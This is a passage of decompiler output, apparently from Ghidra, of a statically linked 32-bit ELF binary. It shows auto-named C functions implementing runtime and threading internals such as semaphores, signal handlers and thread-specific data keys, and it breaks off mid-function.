undefined4 FUN_00405bd0(void)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
  *puVar1 = 0x59;
  return 0xffffffff;
}

// ---- FUN_00405c14 @ 00405c14 ----

undefined4 FUN_00405c14(void)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
  *puVar1 = 0x59;
  return 0xffffffff;
}

// ---- FUN_00405c58 @ 00405c58 ----

undefined4 FUN_00405c58(void)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
  *puVar1 = 0x59;
  return 0;
}

// ---- FUN_00405c9c @ 00405c9c ----

undefined4 FUN_00405c9c(int param_1)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  
  uVar2 = 0;
  if (*(int *)(param_1 + 0xc) != 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0x10;
    uVar2 = 0xffffffff;
  }
  return uVar2;
}

// ---- FUN_00405cec @ 00405cec ----

undefined4 FUN_00405cec(int param_1)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  
  (*(code *)PTR_FUN_004692a8)(param_1,0);
  uVar2 = 0xffffffff;
  if (*(int *)(param_1 + 8) == 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar1 = 0xb;
  }
  else {
    *(int *)(param_1 + 8) = *(int *)(param_1 + 8) + -1;
    uVar2 = 0;
  }
  (*(code *)PTR_FUN_00468f0c)(param_1);
  return uVar2;
}

// ---- FUN_00405d80 @ 00405d80 ----

undefined4 FUN_00405d80(undefined4 *param_1,int param_2,int param_3)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  
  if (param_3 < 0) {
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    uVar2 = 0x16;
  }
  else {
    if (param_2 == 0) {
      param_1[2] = param_3;
      param_1[3] = 0;
      *param_1 = 0;
      param_1[1] = 0;
      return 0;
    }
    puVar1 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    uVar2 = 0x59;
  }
  *puVar1 = uVar2;
  return 0xffffffff;
}

// ---- FUN_00405e04 @ 00405e04 ----

undefined * FUN_00405e04(void)

{
  undefined *puVar1;
  undefined1 auStackX_0 [16];
  
  puVar1 = PTR_LOOP_00468f44;
  if ((auStackX_0 < *(undefined1 **)PTR_DAT_00469298) &&
     ((auStackX_0 < *(undefined1 **)PTR_DAT_0046930c ||
      (puVar1 = PTR_DAT_00469100, *(undefined1 **)PTR_DAT_00468eec <= auStackX_0)))) {
    if (*(int *)PTR_DAT_00469124 != 0) {
      puVar1 = (undefined *)(*(code *)PTR_FUN_00469340)();
      return puVar1;
    }
    puVar1 = (undefined *)(((uint)auStackX_0 | 0x1fffff) - 0x1df);
  }
  return puVar1;
}

// ---- FUN_00405e94 @ 00405e94 ----

undefined4 FUN_00405e94(int param_1,undefined4 param_2)

{
  undefined4 uVar1;
  
  uVar1 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x5e04))();
  (*(code *)PTR_FUN_004692a8)(param_1,uVar1);
  uVar1 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x5ae4))(param_1 + 0xc,param_2);
  (*(code *)PTR_FUN_00468f0c)(param_1);
  return uVar1;
}

// ---- thunk_FUN_0040917c @ 00405f30 ----

void thunk_FUN_0040917c(void)

{
  (*(code *)PTR_FUN_0046916c)();
  return;
}

// ---- FUN_0040621c @ 0040621c ----

undefined4 FUN_0040621c(int param_1)

{
  bool bVar1;
  undefined *puVar2;
  undefined *puVar3;
  int iVar4;
  code *pcVar5;
  undefined1 auStack_38 [16];
  int local_1c;
  undefined *local_18;
  
  iVar4 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x5e04))();
  local_18 = PTR_Elf32_Ehdr_00468b54 + 0x5e94;
  local_1c = param_1;
  (*(code *)PTR_FUN_004692a8)(param_1,iVar4);
  puVar3 = PTR_FUN_00468f0c;
  puVar2 = PTR_Elf32_Ehdr_00468b54;
  if (*(int *)(param_1 + 8) < 1) {
    *(undefined1 *)(iVar4 + 0x1ba) = 0;
    (*(code *)(puVar2 + 0x5b38))(iVar4,&local_1c);
    if ((*(char *)(iVar4 + 0x42) == '\0') || (bVar1 = true, *(char *)(iVar4 + 0x40) != '\0')) {
      (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x5aa0))(param_1 + 0xc,iVar4);
      bVar1 = false;
    }
    (*(code *)PTR_FUN_00468f0c)(param_1);
    if (bVar1) {
      (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x5b38))(iVar4,0);
      pcVar5 = (code *)PTR_FUN_00469288;
    }
    else {
      do {
        (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x5f30))(iVar4);
        if (*(char *)(iVar4 + 0x1ba) != '\0') break;
      } while ((*(char *)(iVar4 + 0x1b8) == '\0') || (*(char *)(iVar4 + 0x40) != '\0'));
      (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x5b38))(iVar4,0);
      pcVar5 = (code *)PTR_FUN_00469288;
      if (*(char *)(iVar4 + 0x1b8) == '\0') {
        return 0;
      }
      if (*(char *)(iVar4 + 0x40) != '\0') {
        return 0;
      }
      *(undefined1 *)(iVar4 + 0x1b8) = 0;
    }
    (*pcVar5)(0xffffffff,auStack_38);
  }
  else {
    *(int *)(param_1 + 8) = *(int *)(param_1 + 8) + -1;
    (*(code *)puVar3)(param_1);
  }
  return 0;
}

// ---- FUN_00406420 @ 00406420 ----

undefined4 FUN_00406420(int param_1)

{
  undefined *puVar1;
  int iVar2;
  undefined4 *puVar3;
  int *piVar4;
  undefined1 auStack_a8 [4];
  undefined4 local_a4;
  int local_a0;
  
  iVar2 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x5e04))();
  if (*(int *)(iVar2 + 0x54) == 0) {
    (*(code *)PTR_FUN_004692a8)(param_1);
    puVar1 = PTR_FUN_00468f0c;
    iVar2 = *(int *)(param_1 + 0xc);
    if (iVar2 == 0) {
      if (*(int *)(param_1 + 8) == 0x7fffffff) {
        puVar3 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
        puVar1 = PTR_FUN_00468f0c;
        *puVar3 = 0x22;
        (*(code *)puVar1)(param_1);
        return 0xffffffff;
      }
      *(int *)(param_1 + 8) = *(int *)(param_1 + 8) + 1;
      (*(code *)puVar1)(param_1);
    }
    else {
      *(undefined4 *)(param_1 + 0xc) = *(undefined4 *)(iVar2 + 8);
      *(undefined4 *)(iVar2 + 8) = 0;
      (*(code *)puVar1)(param_1);
      *(undefined1 *)(iVar2 + 0x1ba) = 1;
      (*(code *)PTR_FUN_00469384)(iVar2);
    }
  }
  else {
    if ((*(int *)PTR_DAT_004690a4 < 0) && (iVar2 = (*(code *)PTR_FUN_00469244)(), iVar2 < 0)) {
      puVar3 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
      *puVar3 = 0xb;
      return 0xffffffff;
    }
    local_a4 = 4;
    local_a0 = param_1;
    do {
      iVar2 = (*(code *)PTR_FUN_00468dd0)(*(undefined4 *)PTR_DAT_004690a4,auStack_a8,0x94);
      if (iVar2 != -1) {
        return 0;
      }
      piVar4 = (int *)(*(code *)PTR_FUN_00468e48)();
    } while (*piVar4 == 4);
  }
  return 0;
}

// ---- FUN_004065f8 @ 004065f8 ----

undefined * FUN_004065f8(void)

{
  undefined *puVar1;
  undefined1 auStackX_0 [16];
  
  puVar1 = PTR_LOOP_00468f44;
  if ((auStackX_0 < *(undefined1 **)PTR_DAT_00469298) &&
     ((auStackX_0 < *(undefined1 **)PTR_DAT_0046930c ||
      (puVar1 = PTR_DAT_00469100, *(undefined1 **)PTR_DAT_00468eec <= auStackX_0)))) {
    if (*(int *)PTR_DAT_00469124 != 0) {
      puVar1 = (undefined *)(*(code *)PTR_FUN_00469340)();
      return puVar1;
    }
    puVar1 = (undefined *)(((uint)auStackX_0 | 0x1fffff) - 0x1df);
  }
  return puVar1;
}

// ---- FUN_00406688 @ 00406688 ----

void FUN_00406688(int param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined1 auStack_30 [16];
  
  iVar1 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x65f8))();
  puVar2 = (undefined4 *)(PTR_00468b48 + param_1 * 4 + -0x69c0);
  if (*(char *)(iVar1 + 0x58) == '\0') {
    iVar3 = *(int *)(iVar1 + 0x54);
    if (iVar3 == 0) {
      *(undefined1 **)(iVar1 + 0x54) = auStack_30;
    }
    (*(code *)*puVar2)(param_1,param_2,param_3);
    if (iVar3 == 0) {
      *(undefined4 *)(iVar1 + 0x54) = 0;
    }
  }
  else {
    *(int *)(iVar1 + 0x20) = param_1;
    *(undefined1 *)(iVar1 + 0x58) = 0;
  }
  return;
}

// ---- FUN_00406750 @ 00406750 ----

void FUN_00406750(int param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined1 auStack_30 [16];
  
  iVar1 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x65f8))();
  puVar2 = (undefined4 *)(PTR_00468b48 + param_1 * 4 + -0x69c0);
  if (*(char *)(iVar1 + 0x58) == '\0') {
    iVar3 = *(int *)(iVar1 + 0x54);
    if (iVar3 == 0) {
      *(undefined1 **)(iVar1 + 0x54) = auStack_30;
    }
    (*(code *)*puVar2)(param_1,param_2,param_3);
    if (iVar3 == 0) {
      *(undefined4 *)(iVar1 + 0x54) = 0;
    }
  }
  else {
    *(int *)(iVar1 + 0x20) = param_1;
    *(undefined1 *)(iVar1 + 0x58) = 0;
  }
  return;
}

// ---- FUN_00406818 @ 00406818 ----

undefined4 FUN_00406818(int param_1,uint *param_2,int param_3)

{
  uint uVar1;
  int iVar2;
  undefined4 uVar3;
  uint uVar4;
  uint uVar5;
  uint *puVar6;
  uint uVar7;
  uint *puVar8;
  uint local_a0;
  undefined *local_9c;
  uint local_98 [34];
  
  if (param_1 == *(int *)PTR_DAT_00468df8) {
    uVar3 = 0x16;
  }
  else {
    uVar3 = 0x16;
    if ((param_1 != *(int *)PTR_DAT_00468e00) &&
       ((param_1 != *(int *)PTR_DAT_00469270 || (param_1 < 1)))) {
      if (param_2 == (uint *)0x0) {
        puVar6 = (uint *)0x0;
      }
      else {
        puVar8 = &local_a0;
        puVar6 = param_2;
        do {
          uVar1 = *puVar6;
          uVar4 = puVar6[1];
          uVar5 = puVar6[2];
          uVar7 = puVar6[3];
          puVar6 = puVar6 + 4;
          *puVar8 = uVar1;
          puVar8[1] = uVar4;
          puVar8[2] = uVar5;
          puVar8[3] = uVar7;
          puVar8 = puVar8 + 4;
        } while (puVar6 != param_2 + 0x24);
        if ((param_2[1] < 2) || (param_1 < 1)) {
          puVar6 = &local_a0;
        }
        else {
          puVar6 = &local_a0;
          if (param_1 < 0x80) {
            if ((*param_2 & 8) == 0) {
              local_9c = PTR_Elf32_Ehdr_00468b54 + 0x6750;
            }
            else {
              local_9c = PTR_Elf32_Ehdr_00468b54 + 0x6688;
            }
          }
        }
      }
      iVar2 = (*(code *)PTR_FUN_004693d4)(param_1,puVar6,param_3);
      uVar3 = 0xffffffff;
      if (iVar2 != -1) {
        if (param_1 - 1U < 0x7f) {
          if (param_3 != 0) {
            *(undefined4 *)(param_3 + 4) = *(undefined4 *)(PTR_00468b48 + param_1 * 4 + -0x69c0);
          }
          if (param_2 != (uint *)0x0) {
            *(uint *)(PTR_00468b48 + param_1 * 4 + -0x69c0) = param_2[1];
            return 0;
          }
        }
        uVar3 = 0;
      }
    }
  }
  return uVar3;
}

// ---- FUN_004069cc @ 004069cc ----

undefined4 FUN_004069cc(undefined4 param_1,undefined4 *param_2)

{
  bool bVar1;
  undefined *puVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  undefined1 auStack_214 [128];
  undefined4 local_194;
  undefined *local_190;
  undefined1 auStack_18c [140];
  undefined1 auStack_100 [240];
  
  iVar3 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x65f8))();
  (*(code *)PTR_FUN_0046903c)(auStack_214);
  iVar5 = 1;
  (*(code *)PTR_FUN_00468e30)(auStack_214,*(undefined4 *)PTR_DAT_00468e00);
  bVar1 = true;
  while (bVar1) {
    iVar4 = (*(code *)PTR_FUN_00468ed8)(param_1,iVar5);
    if (((iVar4 != 0) && (iVar5 != *(int *)PTR_DAT_00468df8)) && (iVar5 != *(int *)PTR_DAT_00468e00)
       ) {
      if (iVar5 != *(int *)PTR_DAT_00469270) {
        (*(code *)PTR_FUN_00468e30)(auStack_214,iVar5);
        if (*(uint *)(PTR_00468b48 + iVar5 * 4 + -0x69c0) < 2) {
          local_190 = PTR_Elf32_Ehdr_00468b54 + 0x65f0;
          (*(code *)PTR_FUN_00469350)(auStack_18c);
          local_194 = 0;
          (*(code *)PTR_FUN_00468b5c)(iVar5,&local_194,0);
        }
      }
    }
    iVar5 = iVar5 + 1;
    bVar1 = iVar5 < 0x81;
  }
  iVar5 = (*(code *)PTR_FUN_0046919c)(auStack_100,1);
  if ((iVar5 == 0) &&
     ((*(undefined1 **)(iVar3 + 0x28) = auStack_100, puVar2 = PTR_FUN_00468d3c,
      *(char *)(iVar3 + 0x42) == '\0' || (*(char *)(iVar3 + 0x40) != '\0')))) {
    *(undefined4 *)(iVar3 + 0x20) = 0;
    *(undefined1 *)(iVar3 + 0x58) = 1;
    (*(code *)puVar2)(auStack_214);
  }
  puVar2 = PTR_FUN_00469230;
  *(undefined4 *)(iVar3 + 0x28) = 0;
  (*(code *)puVar2)();
  *param_2 = *(undefined4 *)(iVar3 + 0x20);
  return 0;
}

// ---- FUN_00406bdc @ 00406bdc ----

undefined4 FUN_00406bdc(uint param_1,undefined4 param_2)

{
  bool bVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 uVar4;
  undefined *puVar5;
  
  puVar5 = PTR_DAT_004691c4 + (param_1 & 0x3ff) * 0x10;
  (*(code *)PTR_FUN_004692a8)(puVar5,0);
  iVar3 = *(int *)(puVar5 + 8);
  bVar1 = true;
  if (iVar3 != 0) {
    bVar1 = *(uint *)(iVar3 + 0x10) != param_1;
  }
  if (bVar1) {
    (*(code *)PTR_FUN_00468f0c)();
    uVar4 = 3;
  }
  else {
    uVar4 = *(undefined4 *)(iVar3 + 0x14);
    (*(code *)PTR_FUN_00468f0c)(puVar5);
    iVar3 = (*(code *)PTR_FUN_00469148)(uVar4,param_2);
    uVar4 = 0;
    if (iVar3 == -1) {
      puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
      uVar4 = *puVar2;
    }
  }
  return uVar4;
}

// ---- FUN_00406ccc @ 00406ccc ----

undefined4 FUN_00406ccc(undefined4 param_1)

{
  undefined4 uVar1;
  int iVar2;
  int *piVar3;
  
  uVar1 = (*(code *)PTR_FUN_00468eb4)();
  iVar2 = (*(code *)PTR_FUN_004690ac)(uVar1,param_1);
  uVar1 = 0;
  if (iVar2 != 0) {
    piVar3 = (int *)(*(code *)PTR_FUN_00468e48)();
    *piVar3 = iVar2;
    uVar1 = 0xffffffff;
  }
  return uVar1;
}

// ---- FUN_00406d48 @ 00406d48 ----

undefined4 FUN_00406d48(int param_1,undefined4 *param_2,undefined4 param_3)

{
  undefined4 uVar1;
  undefined4 *puVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  int iVar6;
  undefined4 *puVar7;
  undefined4 local_90 [32];
  
  if (param_2 != (undefined4 *)0x0) {
    puVar2 = local_90;
    puVar7 = param_2 + 0x20;
    do {
      uVar1 = *param_2;
      uVar3 = param_2[1];
      uVar4 = param_2[2];
      uVar5 = param_2[3];
      param_2 = param_2 + 4;
      *puVar2 = uVar1;
      puVar2[1] = uVar3;
      puVar2[2] = uVar4;
      puVar2[3] = uVar5;
      puVar2 = puVar2 + 4;
    } while (param_2 != puVar7);
    if (param_1 == 2) {
      iVar6 = *(int *)PTR_DAT_00468df8;
    }
    else {
      if (param_1 == 3) {
        (*(code *)PTR_FUN_004691e4)(local_90,*(undefined4 *)PTR_DAT_00468df8);
        uVar1 = *(undefined4 *)PTR_DAT_00468e00;
      }
      else {
        param_2 = local_90;
        if (param_1 != 1) goto LAB_00406e70;
        uVar1 = *(undefined4 *)PTR_DAT_00468e00;
      }
      (*(code *)PTR_FUN_00468e30)(local_90,uVar1);
      iVar6 = *(int *)PTR_DAT_00469270;
      if (iVar6 < 1) {
        param_2 = local_90;
        goto LAB_00406e70;
      }
    }
    param_2 = local_90;
    (*(code *)PTR_FUN_00468e30)(param_2,iVar6);
  }
LAB_00406e70:
  iVar6 = (*(code *)PTR_FUN_00468d30)(param_1,param_2,param_3);
  uVar1 = 0;
  if (iVar6 == -1) {
    puVar2 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    uVar1 = *puVar2;
  }
  return uVar1;
}

// ---- FUN_00406ec0 @ 00406ec0 ----

undefined * FUN_00406ec0(void)

{
  undefined *puVar1;
  undefined1 auStackX_0 [16];
  
  puVar1 = PTR_LOOP_00468f44;
  if ((auStackX_0 < *(undefined1 **)PTR_DAT_00469298) &&
     ((auStackX_0 < *(undefined1 **)PTR_DAT_0046930c ||
      (puVar1 = PTR_DAT_00469100, *(undefined1 **)PTR_DAT_00468eec <= auStackX_0)))) {
    if (*(int *)PTR_DAT_00469124 != 0) {
      puVar1 = (undefined *)(*(code *)PTR_FUN_00469340)();
      return puVar1;
    }
    puVar1 = (undefined *)(((uint)auStackX_0 | 0x1fffff) - 0x1df);
  }
  return puVar1;
}

// ---- FUN_00406f50 @ 00406f50 ----

int FUN_00406f50(int param_1)

{
  int iVar1;
  
  iVar1 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x6ec0))();
  return param_1 * 4 + iVar1 + 0x16c;
}

// ---- FUN_00406fa0 @ 00406fa0 ----

undefined4 FUN_00406fa0(int param_1)

{
  int iVar1;
  
  iVar1 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x6ec0))();
  return *(undefined4 *)(param_1 * 4 + iVar1 + 0x16c);
}

// ---- FUN_00406ff0 @ 00406ff0 ----

undefined4 FUN_00406ff0(int param_1,undefined4 param_2)

{
  int iVar1;
  
  iVar1 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x6ec0))();
  *(undefined4 *)(param_1 * 4 + iVar1 + 0x16c) = param_2;
  return 0;
}

// ---- FUN_0040704c @ 0040704c ----

undefined4 FUN_0040704c(uint param_1)

{
  int iVar1;
  
  if (param_1 < 0x400) {
    iVar1 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x6ec0))();
    iVar1 = *(int *)((param_1 >> 5) * 4 + iVar1 + 0xec);
    if ((iVar1 != 0) && (*(int *)(PTR_00468b48 + param_1 * 8 + -0x67c0) != 0)) {
      return *(undefined4 *)((param_1 & 0x1f) * 4 + iVar1);
    }
  }
  return 0;
}

// ---- FUN_004070ec @ 004070ec ----

void FUN_004070ec(void)

{
  bool bVar1;
  int iVar2;
  int *piVar3;
  int iVar4;
  int iVar5;
  bool bVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  code *pcVar10;
  
  iVar2 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x6ec0))();
  bVar6 = true;
  for (iVar9 = 0; (bVar6 && (bVar6 = false, iVar9 < 4)); iVar9 = iVar9 + 1) {
    for (iVar7 = 0; iVar7 < 0x20; iVar7 = iVar7 + 1) {
      if (*(int *)(iVar7 * 4 + iVar2 + 0xec) != 0) {
        iVar8 = 0;
        while( true ) {
          iVar4 = iVar7 * 0x20 + iVar8;
          bVar1 = 0x1f < iVar8;
          iVar5 = iVar8 * 4;
          iVar8 = iVar8 + 1;
          if (bVar1) break;
          pcVar10 = *(code **)(PTR_00468b48 + iVar4 * 8 + -0x67bc);
          piVar3 = (int *)(iVar5 + *(int *)(iVar7 * 4 + iVar2 + 0xec));
          iVar4 = *piVar3;
          if ((pcVar10 != (code *)0x0) && (iVar4 != 0)) {
            *piVar3 = 0;
            (*pcVar10)(iVar4);
            bVar6 = true;
          }
        }
      }
    }
  }
  (*(code *)PTR_FUN_004692a8)(*(undefined4 *)(iVar2 + 0x1c),iVar2);
  iVar9 = 0;
  while( true ) {
    iVar7 = iVar9 * 4 + iVar2;
    bVar6 = 0x1f < iVar9;
    iVar9 = iVar9 + 1;
    if (bVar6) break;
    iVar8 = *(int *)(iVar7 + 0xec);
    if (iVar8 != 0) {
      (*(code *)PTR_FUN_00468d34)(iVar8);
      *(undefined4 *)(iVar7 + 0xec) = 0;
    }
  }
  (*(code *)PTR_FUN_00468f0c)(*(undefined4 *)(iVar2 + 0x1c));
  return;
}

// ---- FUN_00407258 @ 00407258 ----

undefined4 FUN_00407258(uint param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  
  if ((param_1 < 0x400) && (*(int *)(PTR_00468b48 + param_1 * 8 + -0x67c0) != 0)) {
    iVar1 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x6ec0))();
    iVar4 = (param_1 >> 5) * 4 + iVar1;
    if (*(int *)(iVar4 + 0xec) == 0) {
      iVar2 = (*(code *)PTR_FUN_00469168)(0x20,4);
      if (iVar2 == 0) {
        return 0xc;
      }
      *(int *)(iVar4 + 0xec) = iVar2;
    }
    uVar3 = 0;
    *(undefined4 *)((param_1 & 0x1f) * 4 + *(int *)((param_1 >> 5) * 4 + iVar1 + 0xec)) = param_2;
  }
  else {
    uVar3 = 0x16;
  }
  return uVar3;
}

// ---- FUN_00407350 @ 00407350 ----

undefined4 FUN_00407350(uint param_1)

{
  undefined *puVar1;
  undefined4 uVar2;
  int *piVar3;
  int iVar4;
  int *piVar5;
  
  puVar1 = PTR_00468b48;
  (*(code *)PTR_FUN_0046934c)(PTR_00468b48 + -0x47c0);
  if ((param_1 < 0x400) && (piVar5 = (int *)(PTR_00468b48 + param_1 * 8 + -0x67c0), *piVar5 != 0)) {
    iVar4 = *(int *)PTR_DAT_004690a4;
    piVar5[1] = 0;
    *piVar5 = 0;
    if (iVar4 != -1) {
      piVar3 = (int *)(*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x6ec0))();
      piVar5 = piVar3;
      do {
        if ((*(char *)(piVar5 + 0xb) == '\0') && (piVar5[(param_1 >> 5) + 0x3b] != 0)) {
          *(undefined4 *)((param_1 & 0x1f) * 4 + piVar5[(param_1 >> 5) + 0x3b]) = 0;
        }
        piVar5 = (int *)*piVar5;
      } while (piVar5 != piVar3);
    }
    (*(code *)PTR_FUN_00469164)(PTR_00468b48 + -0x47c0);
    uVar2 = 0;
  }
  else {
    (*(code *)PTR_FUN_00469164)(puVar1 + -0x47c0);
    uVar2 = 0x16;
  }
  return uVar2;
}

// ---- FUN_00407480 @ 00407480 ----

undefined4 FUN_00407480(int *param_1,int param_2)

{
  undefined *puVar1;
  undefined *puVar2;
  int iVar3;
  int *piVar4;
  int iVar5;
  
  (*(code *)PTR_FUN_0046934c)(PTR_00468b48 + -0x47c0);
  puVar2 = PTR_FUN_00469164;
  puVar1 = PTR_00468b48;
  iVar3 = 0;
  do {
    iVar5 = iVar3;
    piVar4 = (int *)(PTR_00468b48 + iVar5 * 8 + -0x67c0);
    if (0x3ff < iVar5) {
      (*(code *)PTR_FUN_00469164)(PTR_00468b48 + -0x47c0);
      return 0xb;
    }
    iVar3 = iVar5 + 1;
  } while (*piVar4 != 0);
  piVar4[1] = param_2;
  *piVar4 = 1;
  (*(code *)puVar2)(puVar1 + -0x47c0);
  *param_1 = iVar5;
  return 0;
}

// ---- FUN_00407560 @ 00407560 ----

void FUN_00407560(undefined4 *param_1,undefined4 *param_2,undefined4 *param_3)

{
  undefined4 *puVar1;
  
  if (param_2 == param_1) {
    puVar1 = param_2;
    if ((undefined4 *)*param_2 == param_3) {
      *param_2 = *param_3;
      return;
    }
    do {
      param_2 = puVar1;
      puVar1 = (undefined4 *)*param_2;
    } while (param_3 != (undefined4 *)*param_2);
  }
  *param_2 = *param_3;
  return;
}

// ---- FUN_004075b8 @ 004075b8 ----

void FUN_004075b8(undefined4 param_1)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  undefined4 local_18;
  undefined4 local_14;
  
  iVar3 = 0;
  while( true ) {
    iVar2 = (*(code *)PTR_FUN_00468f40)(param_1,1);
    bVar1 = iVar3 < 0x32;
    if (iVar2 == 0) break;
    iVar3 = iVar3 + 1;
    if (bVar1) {
      (*(code *)PTR_FUN_00468d60)();
    }
    else {
      local_14 = 0x1e8481;
      local_18 = 0;
      iVar3 = 0;
      (*(code *)PTR_FUN_00469134)(&local_18,0);
    }
  }
  return;
}

// ---- FUN_00407664 @ 00407664 ----

void FUN_00407664(undefined4 *param_1)

{
  undefined *puVar1;
  undefined *puVar2;
  
  puVar1 = PTR_00468b48;
  (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x75b8))(PTR_00468b48 + -0x479c);
  puVar2 = PTR_00468b48;
  *param_1 = *(undefined4 *)(PTR_00468b48 + -0x47a0);
  *(undefined4 **)(puVar2 + -0x47a0) = param_1;
  *(undefined4 *)(puVar1 + -0x479c) = 0;
  return;
}

// ---- thunk_FUN_00409154 @ 004076d4 ----

void thunk_FUN_00409154(void)

{
  (*(code *)PTR_FUN_00469384)();
  return;
}

// ---- FUN_004076f0 @ 004076f0 ----

void FUN_004076f0(undefined4 *param_1)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  int iVar5;
  undefined4 *puVar6;
  
  do {
    while (puVar2 = (undefined4 *)*param_1, puVar2 < (undefined4 *)0x2) {
      if ((undefined4 *)*param_1 == puVar2) {
        *param_1 = 0;
        return;
      }
    }
    iVar5 = -0x80000000;
    puVar1 = puVar2;
    puVar6 = param_1;
    puVar4 = param_1;
    while (puVar3 = puVar1, puVar3 != (undefined4 *)0x1) {
      if (puVar3[2] == 0) {
        if (iVar5 <= *(int *)(puVar3[1] + 0x18)) {
          puVar2 = puVar3;
          iVar5 = *(int *)(puVar3[1] + 0x18);
          puVar6 = puVar4;
        }
        puVar1 = (undefined4 *)*puVar3;
        puVar4 = puVar3;
      }
      else {
        (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x7560))(param_1,puVar4,puVar3);
        (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x7664))(puVar3);
        puVar1 = (undefined4 *)*puVar4;
      }
    }
  } while ((iVar5 == -0x80000000) || (iVar5 = (*(code *)PTR_FUN_00468f40)(puVar2 + 2,1), iVar5 != 0)
          );
  (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x7560))(param_1,puVar6,puVar2);
  (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x76d4))(puVar2[1]);
  return;
}

// ---- FUN_004078ac @ 004078ac ----

undefined * FUN_004078ac(void)

{
  undefined *puVar1;
  undefined1 auStackX_0 [16];
  
  puVar1 = PTR_LOOP_00468f44;
  if ((auStackX_0 < *(undefined1 **)PTR_DAT_00469298) &&
     ((auStackX_0 < *(undefined1 **)PTR_DAT_0046930c ||
      (puVar1 = PTR_DAT_00469100, *(undefined1 **)PTR_DAT_00468eec <= auStackX_0)))) {
    if (*(int *)PTR_DAT_00469124 != 0) {
      puVar1 = (undefined *)(*(code *)PTR_FUN_00469340)();
      return puVar1;
    }
    puVar1 = (undefined *)(((uint)auStackX_0 | 0x1fffff) - 0x1df);
  }
  return puVar1;
}

// ---- thunk_FUN_0040917c @ 0040793c ----

void thunk_FUN_0040917c(void)

{
  (*(code *)PTR_FUN_0046916c)();
  return;
}

// ---- FUN_00407958 @ 00407958 ----

void FUN_00407958(int *param_1,int param_2)

{
  int *piVar1;
  int iVar2;
  int local_20;
  int local_1c;
  undefined4 local_18;
  
  do {
    iVar2 = *param_1;
    piVar1 = (int *)0x1;
    if (iVar2 != 0) {
      if (param_2 == 0) {
        param_2 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x78ac))();
      }
      piVar1 = &local_20;
      local_1c = param_2;
    }
    local_18 = 0;
    local_20 = iVar2;
  } while (*param_1 != iVar2);
  *param_1 = (int)piVar1;
  if (iVar2 != 0) {
    (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x793c))();
  }
  return;
}

// ---- FUN_00407a1c @ 00407a1c ----

void FUN_00407a1c(uint *param_1,uint param_2)

{
  uint uVar1;
  bool bVar2;
  uint uVar3;
  int iVar4;
  
  if ((*param_1 == 0) && (*param_1 == 0)) {
    *param_1 = 1;
  }
  else {
    iVar4 = 0;
    while( true ) {
      do {
        uVar3 = *param_1;
        if ((uVar3 & 1) == 0) {
          bVar2 = true;
          uVar1 = uVar3;
        }
        else {
          if (param_2 == 0) {
            param_2 = (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x78ac))();
          }
          bVar2 = false;
          uVar1 = param_2;
        }
        if (param_2 != 0) {
          *(uint *)(param_2 + 0xc) = uVar3;
        }
      } while (*param_1 != uVar3);
      *param_1 = uVar1 | 1;
      if (bVar2) break;
      while ((*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x793c))(param_2), *(int *)(param_2 + 0xc) != 0) {
        iVar4 = iVar4 + 1;
      }
    }
    while (iVar4 = iVar4 + -1, iVar4 != -1) {
      (*(code *)(PTR_Elf32_Ehdr_00468b54 + 0x76d4))(param_2);
    }
  }
  return;
}

// ---- FUN_00407b70 @ 00407b70 ----

undefined4 FUN_00407b70(uint *param_1)

{
  undefined *puVar1;
  uint uVar2;
  uint uVar3;
  uint *puVar4;
  uint uVar5;
  uint *puVar6;
  int iVar7;
  
  while( true ) {
    while( true ) {
